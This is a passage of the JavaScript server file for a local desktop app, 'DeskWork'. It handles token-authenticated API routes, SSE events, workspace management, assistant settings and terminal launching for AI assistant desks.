// DeskWork server — zero dependencies. HTTP + SSE + static frontend.
// Run: node server/server.js   →  http://localhost:8787

import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { createServer } from "node:http";
import { readFile, writeFile, appendFile, stat, mkdir, readlink } from "node:fs/promises";
import { unlinkSync } from "node:fs";
import path from "node:path";
import os from "node:os";
import { promisify } from "node:util";
import { Store, WS_ROOT, DATA, PI_DEFAULT, MARK_DOUBTS_FIELD, REVIEW_ASSUMPTIONS_FIELD, inside, computerUseOf, imageMime } from "./store.js";
import { AgentManager, listModels, piDefaults } from "./agent.js";
import { piStatus, piVersion } from "./pi.js";
import { completeSetup, connectModel, SetupError, setupStatus } from "./setup.js";
import { ChatManager } from "./chat.js";
import { TeamManager } from "./team.js";
import * as asr from "./asr.js";
import * as computer from "./computer.js";
import * as tools from "./tools.js";
import * as gitlib from "./git.js";
import { reviewAnswerText } from "./assumptions.js";
import { exec, execFile } from "node:child_process";
import { randomBytes, timingSafeEqual } from "node:crypto";

const execFileP = promisify(execFile);

const ROOT = path.resolve(import.meta.dirname, "..");
const PUBLIC = path.join(ROOT, "public");
const PORT = Number(process.env.PORT || 8787);
const HOST = process.env.HOST || "127.0.0.1";
const MAX_BODY = 80 * 1024 * 1024; // base64 payloads get chunky
const MAX_FILE = 24 * 1024 * 1024;
const LEVELS = ["off", "minimal", "low", "medium", "high", "xhigh", "max"]; // pi's reasoning-effort ladder
// how a request reaches this server from the same machine — what seated assistants are handed as
// DESKWORK_API, so a wildcard HOST still gives them an address they can actually dial
const API_BASE = `http://${HOST === "0.0.0.0" || HOST === "::" ? "127.0.0.1" : HOST}:${PORT}`;
let APP_VERSION = "0.0.0";
try { APP_VERSION = JSON.parse(await readFile(path.join(ROOT, "package.json"), "utf8")).version || APP_VERSION; } catch { /* a rig without a package.json still serves */ }

/* ---- the local API's one secret --------------------------------------
   Listening on loopback keeps other machines out, but not the browser already on this one: any page
   can POST to http://127.0.0.1:8787 from a script tag, and a desk accepts writes that rename, delete
   and fire. So every /api request has to carry a token minted at boot. The page gets it in a meta tag
   of its own HTML (a cross-origin page cannot read that), the desk skill and the bundled toolchain
   scripts get it in their environment, and EventSource — which cannot set headers — carries it in the
   only place it can, the query string. DESKWORK_ALLOW_ANON=1 is the probe rig's escape hatch and is
   never on for a human. */
const TOKEN = process.env.DESKWORK_API_TOKEN || randomBytes(24).toString("hex");
const ANON = process.env.DESKWORK_ALLOW_ANON === "1";

function tokenEq(a, b) {
  const x = Buffer.from(String(a ?? ""));
  const y = Buffer.from(String(b ?? ""));
  return x.length === y.length && timingSafeEqual(x, y);
}
function authorized(req, url) {
  if (ANON) return true;
  const h = req.headers["x-deskwork-token"];
  if (typeof h === "string" && tokenEq(h, TOKEN)) return true;
  return req.method === "GET" && url.pathname === "/api/events" && tokenEq(url.searchParams.get("token"), TOKEN);
}

/* ---- single-instance guard ------------------------------------------
   The registry and every desk are plain files under workspaces/, and each
   server caches the registry in memory. Two live servers on one folder
   silently clobber each other's writes — desks appear to switch themselves
   or never clear. Exactly one server may own the workspace folder. */
const LOCK = path.join(WS_ROOT, ".server.lock");
async function acquireLock() {
  await mkdir(path.dirname(LOCK), { recursive: true });
  let cur = null;
  try { cur = JSON.parse(await readFile(LOCK, "utf8")); } catch { /* none or corrupt — ours */ }
  if (cur?.pid && cur.pid !== process.pid) {
    let alive = false;
    try { process.kill(cur.pid, 0); alive = true; } catch (e) { alive = e.code === "EPERM"; }
    if (alive) {
      console.error(
        `[deskwork] another server (pid ${cur.pid}${cur.port ? ` on port ${cur.port}` : ""}) already owns workspaces/.\n` +
        `[deskwork] Two servers on one desk folder corrupt the registry — stop pid ${cur.pid} first.`);
      process.exit(1);
    }
    console.error(`[deskwork] reclaiming stale lock of dead pid ${cur.pid}`);
  }
  await writeFile(LOCK, JSON.stringify({ pid: process.pid, port: PORT, token: TOKEN, at: Date.now() }), { mode: 0o600 });
}
function releaseLock() {
  try { unlinkSync(LOCK); } catch { /* already gone */ }
}

const MIME = {
  ".html": "text/html; charset=utf-8",
  ".css": "text/css; charset=utf-8",
  ".js": "text/javascript; charset=utf-8",
  ".json": "application/json; charset=utf-8",
  ".png": "image/png",
  ".jpg": "image/jpeg",
  ".jpeg": "image/jpeg",
  ".gif": "image/gif",
  ".webp": "image/webp",
  ".svg": "image/svg+xml",
  ".ico": "image/x-icon",
  ".woff2": "font/woff2",
  ".webmanifest": "application/manifest+json",
  ".bmp": "image/bmp",
  ".avif": "image/avif",
};

const store = new Store();
const clients = new Set();

/* Every frame on the stream is numbered and kept in a ring, so a tab that wakes up (or a server
   that was restarted under it) can ask for what it missed instead of quietly losing it. This
   matters now that the stream carries the attention ledger: a missed frame used to be a missed
   turn, and a missed notification. A client whose id has scrolled out of the ring is told to
   resync, and its catch-up comes from the ledger rather than from the buffer. */
const RING_MAX = 400;
const ring = [];
let evSeq = 0;

function emit(ev) {
  const id = ++evSeq;
  ring.push({ id, ev });
  if (ring.length > RING_MAX) ring.shift();
  const line = `id: ${id}\ndata: ${JSON.stringify(ev)}\n\n`;
  for (const res of clients) {
    try {
      res.write(line);
    } catch { }
  }
  /* The one silent failure this server can still see: a need was raised and nobody was
     listening. The ledger keeps it; the next listener gets the news. Say it in the log either way. */
  if ((ev.t === "attention" || ev.t === "attention-nudge") && clients.size === 0)
    console.log(`[deskwork] nobody was listening: ${ev.w} — ${ev.headline || ev.need} (the ledger holds it until someone is)`);
  return id;
}

/* The last 25 notification attempts any window reported, newest last. Diagnostics only — never
   desk contents — and the answer to "did it fail, or did macOS swallow it?" without a terminal. */
const notifyLog = [];
function noteNotify(row) {
  notifyLog.push({ at: Date.now(), ...row });
  if (notifyLog.length > 25) notifyLog.shift();
  console.log(`[deskwork] knock ${row.outcome}${row.ws ? ` at ${row.ws}` : ""}${row.need ? ` (${row.need})` : ""}${row.why ? ` — ${row.why}` : ""}`);
  return notifyLog.length;
}

const agent = new AgentManager(store, emit, { apiBase: API_BASE, apiToken: TOKEN });
// the side chats: separate sessions, separate event names, no part in any desk view
const chat = new ChatManager(store, emit, { apiBase: API_BASE, apiToken: TOKEN });
// the teams: subagents a desk employs through Waka. It holds the agent manager so a finished
// subagent can wake Waka (server/team.js wakeWaka -> AgentManager.wakeFromTeam).
const team = new TeamManager(store, emit, agent, { apiBase: API_BASE, apiToken: TOKEN });

// ---------- helpers ----------

/* The page runs from this server and nowhere else: no inline script, no CDN, no framed desk. Inline
   *styles* stay allowed because every sheet carries its own CSS custom properties, which is a style
   attribute, not a script hole. */
const SECURITY_HEADERS = {
  "content-security-policy": "default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' data: blob:; media-src 'self' blob:; connect-src 'self'; worker-src 'self'; frame-ancestors 'none'; base-uri 'none'; form-action 'self'",
  "x-content-type-options": "nosniff",
  "referrer-policy": "no-referrer",
};

function json(res, status, obj) {
  const body = JSON.stringify(obj);
  res.writeHead(status, { "content-type": "application/json; charset=utf-8", "content-length": Buffer.byteLength(body), ...SECURITY_HEADERS });
  res.end(body);
}

/* Does this request claim to come from the desk's own page? A browser always sends Origin on a POST,
   so a cross-origin page trying the desk's write routes is stopped here; a script on this machine
   that sends no Origin at all is already inside the machine, which is a different threat and not one
   a loopback server can answer. Only the git write routes ask. */
function sameOrigin(req) {
  const o = req.headers.origin;
  if (!o) return true;
  try {
    return new URL(o).host === (req.headers.host || "");
  } catch {
    return false;
  }
}

function readBody(req) {
  return new Promise((resolve, reject) => {
    let size = 0;
    const chunks = [];
    req.on("data", (c) => {
      size += c.length;
      if (size > MAX_BODY) {
        reject(Object.assign(new Error("body too large"), { status: 413 }));
        req.destroy();
        return;
      }
      chunks.push(c);
    });
    req.on("end", () => resolve(Buffer.concat(chunks)));
    req.on("error", reject);
  });
}

async function readJsonBody(req) {
  const raw = await readBody(req);
  if (!raw.length) return {};
  try {
    return JSON.parse(raw.toString("utf8"));
  } catch {
    throw Object.assign(new Error("invalid JSON body"), { status: 400 });
  }
}

/* ---- where the dictation flight recorder lands ------------------------
   Dictation happens entirely inside the page and leaves nothing behind, so the
   page posts every moment it measured to /api/voice-log and it is appended to one
   file per day. GET renders the same records as plain text on purpose: the answer
   to "what went wrong" should be readable without a JSON tool or a second window.
   These logs are diagnostics, never desk contents — they are not items, not memos,
   and nothing reads them back into an agent's context. */
const LOG_DIR = path.join(DATA, "logs");
const voiceLogFile = (day) => path.join(LOG_DIR, `voice-${day || new Date().toISOString().slice(0, 10)}.jsonl`);

async function appendVoiceLog(rec) {
  await mkdir(LOG_DIR, { recursive: true });
  const file = voiceLogFile();
  const lines = Array.isArray(rec.lines) ? rec.lines.slice(0, 2000) : [];
  await appendFile(file, JSON.stringify({
    at: new Date().toISOString(),
    session: String(rec.session || "?").slice(0, 16),
    startedAt: rec.startedAt || null,
    reason: String(rec.reason || "").slice(0, 40),
    desk: String(rec.desk || "").slice(0, 60),
    ua: String(rec.ua || "").slice(0, 300),
    meta: rec.meta && typeof rec.meta === "object" ? rec.meta : null,
    total: rec.total || lines.length,
    lines,
  }) + "\n", "utf8");
  // a failed dictation must announce itself in the terminal too, or it stays invisible
  const verdict = lines.filter((l) => /error|give|denied|blocked|nothing|mute/i.test(l)).slice(-3);
  console.log(`[voice] ${rec.reason || "log"} · session ${rec.session} · ${lines.length} line(s) → ${path.relative(ROOT, file)}` +
    (verdict.length ? `\n[voice]   ${verdict.join("\n[voice]   ")}` : ""));
  return file;
}

/* Render the last n recorded sessions as one readable block. Days are separate
   files, so walk backwards until n sessions are in hand. */
async function voiceLogText(n) {
  const want = Math.max(1, Math.min(200, Number(n) || 5));
  const out = [];
  for (let back = 0; back < 14 && out.length < want; back++) {
    const d = new Date(Date.now() - back * 86400000).toISOString().slice(0, 10);
    let raw = "";
    try { raw = await readFile(voiceLogFile(d), "utf8"); } catch { continue; }
    const recs = raw.split("\n").filter(Boolean).map((l) => { try { return JSON.parse(l); } catch { return null }; }).filter(Boolean);
    const take = recs.slice(-(want - out.length));
    for (const r of take.reverse()) {
      const bits = [`${r.at} · session ${r.session}`];
      if (r.reason) bits.push(`ended: ${r.reason}`);
      if (r.desk) bits.push(`desk: ${r.desk}`);
      if (r.ua) bits.push(r.ua.slice(0, 90));
      out.push(`\n${"=".repeat(72)}\n${bits.join(" · ")}\n${(r.meta && r.meta.env) || ""}\n${(r.lines || []).join("\n")}`);
    }
  }
  return out.length ? out.join("\n") : "(nothing logged yet — dictate something and press the mic's copy log)";
}

/* Ask the OS for a folder. The browser's <input webkitdirectory> only yields
   relative paths, so a real path reference needs the native picker — this
   server runs on the same machine the folder lives on. macOS only; everywhere
   else (and any failure) the client falls back to a typed path.
   Resolves { path } | { cancelled } | { unavailable }. */
function pickFolder() {
  if (process.platform !== "darwin") return Promise.resolve({ unavailable: true });
  return new Promise((resolve) => {
    exec(`osascript -e 'POSIX path of (choose folder with prompt "Add a folder to the desk")'`, { timeout: 120000 }, (err, out) => {
      if (!err) return resolve({ path: out.trim().replace(/[/\\]+$/, "") || "" });
      const spawnFailed = err.code === "ENOENT" || /not found|no such file/i.test(String(err.stderr || ""));
      resolve(spawnFailed ? { unavailable: true } : { cancelled: true });
    });
  });
}

/* ---- the live target of a folder sheet, in one place -------------------------------
   meta.ref is what the human linked; the symlink under desk/folders/ is the desk's own copy of that
   intention. The work happens at the target, so every route that reaches into a linked folder
   resolves it the same way: only an item id is ever accepted from the network, the sheet is asserted
   to sit inside the desk before the reference is followed, and a target that has gone away is a 410
   — "not there any more" is not the same fact as "not a folder", and the client says them apart. */
async function folderTarget(id, item) {
  if (!item) throw Object.assign(new Error("not found"), { status: 404 });
  if (item.kind !== "folder") throw Object.assign(new Error("only folder sheets have a folder behind them"), { status: 404 });
  const dir = store.wsDir(id);
  const link = path.resolve(dir, item.path);
  if (!inside(dir, link)) throw Object.assign(new Error("the sheet does not sit inside the desk"), { status: 400 });
  let target = item.meta?.ref || null;
  if (!target) {
    try { target = path.resolve(dir, await readlink(link)); } catch { target = null; }
  }
  if (!target) throw Object.assign(new Error("the folder is no longer there"), { status: 410 });
  const st = await stat(target).catch(() => null);
  if (!st || !st.isDirectory()) throw Object.assign(new Error("the folder is no longer there"), { status: 410 });
  return { dir, target };
}

/* open an absolute path with the OS default handler for its extension.
   macOS reports honest exits (a missing association must reach the user);
   explorer.exe exits non-zero even on success and xdg-open inherits its
   child's code, so there a launch is taken on faith. */
function openWith(abs) {
  const [cmd, args] = process.platform === "darwin" ? ["open", [abs]]
    : process.platform === "win32" ? ["explorer", [abs]]
      : ["xdg-open", [abs]];
  return new Promise((resolve, reject) => {
    execFile(cmd, args, { timeout: 5000 }, (err, _out, stderr) => {
      if (!err || err.killed || process.platform !== "darwin") return resolve();
      reject(new Error(String(stderr || "").trim() || err.message));
    });
  });
}

/* ---- open a terminal at a folder ---------------------------------------
   Auto-detect, prefer Ghostty, cache the answer, re-check when a launch reports
   the binary itself vanished (or Ghostty stops answering `open`). Every launch is
   execFile with an argv array — never a shell string — so a folder name carrying a
   space, a quote or a `$` cannot break out of the command.

   The button must land in *this* folder and nowhere else: the sheet is a promise about
   a directory, so a launch that opens the window somewhere else is a failure even though
   `open` exits 0 — the answer has to be read off the shell that comes up, not off the exit code. */
let ghosttyBroken = false; // set when Ghostty was chosen and the launch then failed — the re-detect lands on Terminal
async function pathExists(p) {
  try { await stat(p); return true; } catch { return false; }
}
function termCandidates() {
  if (process.platform === "darwin") {
    const out = [];
    if (!ghosttyBroken) {
      out.push({
        name: "Ghostty",
        cmd: "open",
        /* `window-save-state=never` is not decoration. `-n` is the only way macOS lets you ask
           Ghostty for a window (the CLI refuses to open windows on macOS, `+new-window` is a Linux
           action), and a brand-new instance is handed the windows the last one died with: macOS
           restores them, restored windows carry their old working directory, and the restored
           window wins over `--working-directory` — no second window at the asked folder ever
           appears. That is the whole bug: the button opened a terminal wherever the last closed
           Ghostty window had been, which is usually a folder belonging to another desk. With
           restoration off, 8/8 launches landed in the asked folder; without it, 0/4. */
        args: (abs) => ["-na", "Ghostty", "--args", `--working-directory=${abs}`, "--window-save-state=never"],
        probe: async () =>
          (await pathExists("/Applications/Ghostty.app")) ||
          (await pathExists(path.join(os.homedir(), "Applications", "Ghostty.app"))),
      });
    }
    out.push({ name: "Terminal", cmd: "open", args: (abs) => ["-a", "Terminal", abs], probe: async () => true });
    return out;
  }
  if (process.platform === "win32") {
    return [{ name: "cmd", cmd: "cmd", args: (abs) => ["/c", "start", "", "cmd", "/K", "cd", "/d", abs], probe: async () => true }];
  }
  // Linux: the first emulator actually on PATH, each with its own working-directory flag
  const shapes = {
    "x-terminal-emulator": (abs) => [`--working-directory=${abs}`],
    "gnome-terminal": (abs) => [`--working-directory=${abs}`],
    konsole: (abs) => [`--workdir`, abs],
    "xfce4-terminal": (abs) => [`--working-directory=${abs}`],
    alacritty: (abs) => [`--working-directory`, abs],
  };
  return Object.entries(shapes).map(([cmd, args]) => ({
    name: cmd,
    cmd,
    args: (abs) => args(abs),
    probe: async () => { try { await execFileP("which", [cmd]); return true; } catch { return false; } },
  }));
}
async function detectTerminal() {
  for (const c of termCandidates()) if (await c.probe()) return c;
  return null;
}
async function openTerminal(abs) {
  const t = await detectTerminal();
  if (!t) throw new Error("no terminal emulator found on this machine");
  try {
    await execFileP(t.cmd, t.args(abs), { timeout: 8000 });
  } catch (e) {
    if (t.name === "Ghostty") { // installed when detected, gone (or refusing) now — re-detect onto Terminal.app
      ghosttyBroken = true;
      const t2 = await detectTerminal();
      if (t2) return execFileP(t2.cmd, t2.args(abs), { timeout: 8000 }).catch((e2) => { throw new Error(String(e2.stderr || e2.message || e2).trim()); });
    }
    if (e.code === "ENOENT") { throw new Error(`${t.name} is no longer here`); }
    throw new Error(String(e.stderr || e.message || e).trim() || `${t.name} failed`);
  }
}

async function serveStatic(res, urlPath) {
  let rel = urlPath === "/" ? "index.html" : urlPath.slice(1);
  rel = rel.split("?")[0];
  if (rel.includes("..")) return json(res, 400, { error: "bad path" });
  const file = path.join(PUBLIC, rel);
  if (!file.startsWith(PUBLIC)) return json(res, 400, { error: "bad path" });
  try {
    /* The desk's own HTML is where the token is handed to the page. Injected on the way out, so the
       file on disk stays a plain page and a copied public/ never carries a live secret. */
    if (rel === "index.html") {
      const text = await readFile(file, "utf8");
      const meta = `<meta name="deskwork-token" content="${TOKEN}">`;
      const html = text.includes("<head>") ? text.replace("<head>", `<head>\n  ${meta}`) : meta + text;
      res.writeHead(200, {
        "content-type": MIME[".html"],
        "content-length": Buffer.byteLength(html),
        "cache-control": "no-store",
        ...SECURITY_HEADERS,
      });
      return res.end(html);
    }
    const data = await readFile(file);
    res.writeHead(200, {
      "content-type": MIME[path.extname(file)] || "application/octet-stream",
      "content-length": data.length,
      "cache-control": "no-store",
      ...SECURITY_HEADERS,
    });
    res.end(data);
  } catch {
    res.writeHead(404, { "content-type": "text/plain" });
    res.end("not found");
  }
}

// ---------- routes ----------

const STACKS = ["specs", "notes", "files", "images", "folders", "agent"];

async function emitShelf(id) {
  emit({ t: "shelf", items: await store.listShelf(id), w: id });
}

/* One desk's share of a memo sweep — mark-all-read and its undo both travel this road. The store
   moves the memos, every frame says which desk it speaks for, and the ledger is recomputed from what
   is left: that is what takes the switcher dot and any banner still holding this desk away. */
async function sweepDesk(id, move) {
  const moved = await move(id);
  for (const memo of moved) emit({ t: "memo", phase: "update", memo, w: id });
  if (moved.length) await agent.touchMemos(id);
  return moved;
}

/* The same for the mark half: the desk's own status frame, one per mark it moved, exactly as
   /api/marks/status emits one. Every reader of the margin — the tray's rows, the cards' pens, an open
   viewer's column — re-reads the marks file when it hears one, so the tray never keeps its own copy of what
   waits. */
async function sweepMarksDesk(id, move) {
  const moved = await move(id);
  for (const mark of moved) emit({ t: "marks", w: id, sheetId: mark.sheetId, phase: "status", mark });
  return moved;
}

// a desk deleted while a whole-household sweep was walking the registry has nothing left to read
async function sweepOrSkip(id, move) {
  try {
    return await sweepDesk(id, move);
  } catch (e) {
    if (e && e.status === 404) return [];
    throw e;
  }
}

async function sweepMarksOrSkip(id, move) {
  try {
    return await sweepMarksDesk(id, move);
  } catch (e) {
    if (e && e.status === 404) return [];
    throw e;
  }
}

/* A desk that opens as an empty grid explains nothing. The very first desk gets one note: what the
   surfaces are, and that ⌘↵ is the whole gesture. It is a normal note the human can delete. */
async function seedFirstDesk(id) {
  const rel = "desk/notes/welcome.md";
  const text = `# Welcome to your desk

Drop files, notes, images or a folder on the desk, then write a line under it and press **⌘↵** to
summon the assistant. It reads what is here and leaves its work in *Waka's papers*.

- **specs** and **notes** are for what you are thinking with.
- **files**, **images** and **folders** are the raw material. A folder on the desk is a link to the
  real folder — the app never copies it.
- The **shelf** holds sheets you take off the desk. Nothing is deleted until you empty it.

Everything stays on this Mac except what you hand the assistant, which goes to the model provider
you connected during setup.
`;
  const dir = store.wsDir(id);
  await writeFile(path.join(dir, rel), text);
  await store.addItem(id, { kind: "note", title: "welcome.md", relPath: rel, size: Buffer.byteLength(text), source: "user" });
}

async function activeId() {
  let id = await store.activeId();
  if (!id) {
    const ws = await store.create("My first desk");
    await seedFirstDesk(ws.id).catch((e) => console.error("[deskwork] welcome note failed:", e.message));
    id = ws.id;
  }
  return id;
}

// Each browser tab says which desk it is looking at (?ws=). The registry's
// activeId is only the fallback for clients that don't say — desks are
// addressed per request, so several can be worked on at the same time.
async function deskOf(url) {
  const id = url.searchParams.get("ws") || (await activeId());
  store.wsDir(id); // 404 for unknown desks
  return id;
}

async function api(req, res, url) {
  const p = url.pathname;
  const m = (re) => p.match(re);
  const method = req.method;

  if (!authorized(req, url)) {
    return json(res, 401, {
      error: "this request did not carry the desk's token",
      hint: "open the desk from the address the server printed, or set DESKWORK_API_TOKEN when calling it by hand",
    });
  }

  // ---- boot / workspaces ----
  if (method === "GET" && p === "/api/boot") {
    const boot = await store.list();
    return json(res, 200, boot);
  }
  /* What a bug report needs, with nothing of the desk in it: versions, whether each optional piece
     is here, and the last few knock outcomes — never a file name, a headline, a key or a token. */
  if (method === "GET" && p === "/api/setup") return json(res, 200, await setupStatus());

  /* Save a provider key, then ask pi whether it now considers the provider ready. The key is also the
     only thing a stranger has to type: the default model is chosen for them from what the provider
     actually offers. */
  if (method === "POST" && p === "/api/setup/model") {
    try {
      const out = await connectModel(await readJsonBody(req));
      return json(res, out.ok ? 200 : 422, out);
    } catch (e) {
      return json(res, e instanceof SetupError ? e.status : 400, { error: e.message || String(e) });
    }
  }

  if (method === "POST" && p === "/api/setup/complete") {
    try {
      return json(res, 200, await completeSetup(await readJsonBody(req).catch(() => ({}))));
    } catch (e) {
      return json(res, 400, { error: e.message || String(e) });
    }
  }

  if (method === "GET" && p === "/api/diagnostics") {
    const [dictation, toolRows, cu] = await Promise.all([asr.status(), tools.rows(), computer.status()]);
    let models = [];
    try { models = (await listModels()).slice(0, 40); } catch { /* a broken pi is itself worth reporting, not a 500 */ }
    const boot = await store.list();
    return json(res, 200, {
      app: APP_VERSION,
      node: process.versions.node,
      electron: process.versions.electron || null,
      platform: `${process.platform}-${process.arch}`,
      os: os.release(),
      server: { port: PORT, loopback: ["127.0.0.1", "localhost", "::1"].includes(HOST), token: "required" },
      desks: boot.workspaces.length,
      assistant: { defaultModel: PI_DEFAULT, models, runtime: await piStatus() },
      dictation: {
        ready: dictation.ready, version: dictation.version,
        model: dictation.model?.name || null, autoBoot: dictation.env.autostart,
        can: dictation.can,
      },
      computerUse: { ready: cu.ready, enabled: cu.enabled, version: cu.version },
      tools: toolRows.tools.map((t) => ({ id: t.id, state: t.state, ready: t.ready, autoBoot: t.autoBoot })),
      notify: notifyLog.map((n) => ({ at: n.at, outcome: n.outcome, need: n.need || null, why: n.why || null })),
    });
  }

  /* Re-fetch the pinned assistant into the data folder. The app bundle is signed and must not be
     written to, so the repaired copy lives where a user can write and is picked first by piRuntime(). */
  if (method === "POST" && (p === "/api/assistant/repair" || p === "/api/setup/assistant/repair")) {
    const script = path.join(ROOT, "scripts/fetch-pi.mjs");
    const dest = path.join(DATA, "vendor/pi");
    const env = { ...process.env };
    if (process.versions.electron) env.ELECTRON_RUN_AS_NODE = "1"; // the app binary, behaving as node
    try {
      const { stdout, stderr } = await execFileP(process.execPath, [script, "--dest", dest, "--force"], {
        timeout: 240000,
        maxBuffer: 8 * 1024 * 1024,
        env,
      });
      const status = await piStatus({ refresh: true });
      return json(res, status.ready ? 200 : 500, { ok: status.ready, status, tail: `${stdout}${stderr}`.slice(-2000) });
    } catch (e) {
      return json(res, 502, { ok: false, error: String(e.stderr || e.message || e).slice(-2000) });
    }
  }

  if (method === "POST" && p === "/api/workspaces") {
    const { name } = await readJsonBody(req);
    const ws = await store.create(name || "Untitled desk");
    emit({ t: "workspaces", activeId: ws.id });
    return json(res, 200, ws);
  }
  let mm = m(/^\/api\/workspaces\/([^/]+)\/(select|rename|delete)$/);
  if (mm && method === "POST") {
    const [, id, act] = mm;
    if (act === "select") {
      // only moves the default for tabs that don't name a desk — it must
      // never disturb another desk's seated assistant
      const ws = await store.select(id);
      emit({ t: "workspaces", activeId: id });
      return json(res, 200, ws);
    }
    if (act === "rename") {
      const { name } = await readJsonBody(req);
      const ws = await store.rename(id, name);
      emit({ t: "workspaces" });
      return json(res, 200, ws);
    }
    if (act === "delete") {
      agent.remove(id); // this desk's assistant leaves with it; others keep working
      chat.remove(id); // and so does its side chat, process included
      const r = await store.remove(id);
      emit({ t: "workspaces", activeId: r.activeId });
      return json(res, 200, { ok: true, activeId: r.activeId });
    }
  }
  // ---- reveal the desk's folder in Finder / Explorer ----
  if (method === "POST" && p === "/api/workspaces/reveal") {
    const body = await readJsonBody(req).catch(() => ({}));
    const id = body.id || (await deskOf(url));
    const dir = store.wsDir(id);
    try { await stat(dir); } catch { return json(res, 404, { error: "desk folder not found" }); }
    const child = process.platform === "darwin" ? execFile("open", [dir])
      : process.platform === "win32" ? exec(`explorer ${JSON.stringify(dir)}`)
        : execFile("xdg-open", [dir]);
    child.on("error", (e) => console.error("[deskwork] reveal failed:", e.message));
    return json(res, 200, { dir });
  }
  // ---- assistant settings: the global default + this desk's override (model + reasoning effort) ----
  if (p === "/api/settings") {
    const id = await deskOf(url);
    if (method === "GET") {
      const [settings, global, effective] = await Promise.all([
        store.getSettings(id), store.getGlobalSettings(), store.effectiveSettings(id),
      ]);
      let models = [];
      try { models = await listModels(); } catch (e) { console.error("[deskwork] list-models failed:", e.message); }
      return json(res, 200, { settings, global, effective, piDefault: await piDefaults(), models, desk: id });
    }
    if (method === "POST") {
      /* Body: { global?: {model, thinking, computerUse}, desk?: {model, thinking} }. Both layers in one
         request, because the dialog edits them side by side and half-saving them is how you end up
         with a desk that inherits something nobody chose. A bare {model, thinking} body is the old
         shape and means the desk layer. */
      const b = await readJsonBody(req);
      const layers = { global: b.global, desk: b.desk ?? (b.model !== undefined || b.thinking !== undefined ? b : null) };
      const out = {};
      let turnedOn = null; // the machine switch, when this request is the one that flipped it on
      for (const [scope, val] of Object.entries(layers)) {
        if (!val) continue;
        const patch = {};
        if (val.computerUse !== undefined) {
          // one layer only, on purpose: the driver, its daemon and the macOS grants are the machine's,
          // so a desk that said "yes" while the machine said "no" would only promise hands it cannot have
          if (scope !== "global") return json(res, 400, { error: "Computer Use is a machine-wide switch — it has no per-desk layer" });
          if (typeof val.computerUse !== "boolean") return json(res, 400, { error: "computerUse must be true or false" });
          patch.computerUse = val.computerUse;
          if (val.computerUse && !computerUseOf(await store.getGlobalSettings())) turnedOn = true;
        }
        /* *Mark your doubts* and *check the assumptions* are the two opt-ins that cost attention and
           not permissions, so both layers take them — unlike Computer Use. `""`/null is "nobody chose
           here', and the two flatten the same way in store.effectiveSettings. */
        for (const field of [MARK_DOUBTS_FIELD, REVIEW_ASSUMPTIONS_FIELD]) {
          if (val[field] === undefined) continue;
          const v = val[field];
          if (v === "" || v === null) patch[field] = null;
          else if (typeof v === "boolean") patch[field] = v;
          else return json(res, 400, { error: `${field} must be true, false or null` });
        }
        for (const k of ["model", "thinking"]) {
          const v = val[k];
          if (v === undefined) continue; // field not in the form — leave it as it stands
          if (v === null || v === "") { patch[k] = null; continue; } // desk: inherit the global; global: pi's own config
          if (v === PI_DEFAULT) {
            if (scope !== "desk") return json(res, 400, { error: `"${PI_DEFAULT}" is a desk-level choice only` });
            patch[k] = PI_DEFAULT;
          } else if (k === "thinking") {
            if (!LEVELS.includes(v)) return json(res, 400, { error: `thinking must be one of ${LEVELS.join(", ")}, "${PI_DEFAULT}" or null` });
            patch[k] = v;
          } else {
            if (typeof v !== "string" || !/^[\w.\-~]+(\/[\w.\-~:]+)+$/.test(v))
              return json(res, 400, { error: `model must be provider/modelId, "${PI_DEFAULT}" or null` });
            patch[k] = v;
          }
        }
        out[scope] = scope === "global" ? await store.setGlobalSettings(patch) : await store.setSettings(id, patch);
      }
      // NOTE: pi 0.84.4 crashes ("cannot use null as iterable") on RPC
      // set_model / set_thinking_level — settings can only be applied at spawn.
      const [settings, global, effective] = await Promise.all([
        store.getSettings(id), store.getGlobalSettings(), store.effectiveSettings(id),
      ]);
      emit({ t: "settings", settings, global, effective, w: id });
      /* Turning Computer Use on is the asking that the "auto-install" half of the feature waits for:
         the human just clicked, so fetching the driver and making sure a daemon is answering happens
         now — with every command in the server terminal and the row in this same dialog showing the
         progress. Switching it off touches nothing: the driver may be in use by another agent on this
         machine, and the switch is DeskWork's permission, not the machine's only user. */
      if (turnedOn) computer.ensureReady({ reason: "Computer Use was just switched on" }).catch((e) => console.error("[cua-driver]", e.message));
      const stale = await agent.staleSettings(); // desks still seated on the old values
      const seatedState = agent.snapshot(id).state;
      return json(res, 200, {
        ok: true, settings, global, effective, desk: id,
        computerUse: computerUseOf(global),
        saved: out, stale, seated: seatedState !== "off", state: seatedState,
      });
    }
  }

  // ---- send the desks listed here away so they sit back down with the settings on disk ----
  if (method === "POST" && p === "/api/settings/reseat") {
    const b = await readJsonBody(req).catch(() => ({}));
    const ids = Array.isArray(b.ids) ? b.ids.filter((x) => typeof x === "string") : [];
    const done = agent.reseat(ids);
    return json(res, 200, { ok: true, reseated: done });
  }

  /* ---- the prompt library: prompts the human kept, one click from the box that asked for them ----
     Deliberately not desk-scoped: the library is the human's, not the desk's, so a prompt saved on
     one task is waiting on the next one. The `?ws=` a client appends to every non-global route is
     simply not read here — there is nothing per desk to name. */
  if (p === "/api/prompts") {
    if (method === "GET") return json(res, 200, { prompts: await store.listPrompts() });
    if (method === "POST") {
      const b = await readJsonBody(req);
      try {
        const r = await store.savePrompt({ title: b.title, text: b.text, id: b.id });
        emit({ t: "prompts" }); // any other open tab shows the new sheet too
        return json(res, 200, { ...r, prompts: await store.listPrompts() });
      } catch (e) {
        return json(res, e.status || 400, { error: e.message });
      }
    }
  }
  if (method === "POST" && p === "/api/prompts/delete") {
    const b = await readJsonBody(req);
    if (typeof b.id !== "string" || !b.id) return json(res, 400, { error: "which prompt?" });
    const r = await store.deletePrompt(b.id);
    emit({ t: "prompts" });
    return json(res, 200, r);
  }
  /* Using one is what moves it up the list — sent when the words land in a box, because that is the
     moment the human decided this prompt was the one they wanted. */
  if (method === "POST" && p === "/api/prompts/use") {
    const b = await readJsonBody(req);
    if (typeof b.id !== "string" || !b.id) return json(res, 400, { error: "which prompt?" });
    const r = await store.usePrompt(b.id);
    emit({ t: "prompts" });
    return json(res, 200, r);
  }

  /* ---- the assumption review: the gate between reading the desk and building on it ----
     Three doors, and each is used by exactly one party:
       POST /api/assumptions/open     the extension's tool opens a review and then blocks (server/deskwork.ts)
       GET  /api/assumptions/<id>     …and polls this until the human has answered
       POST /api/assumptions/answer   the browser posts what the human pressed
     A review is the desk's own record and belongs to the turn that opened it, so every route names
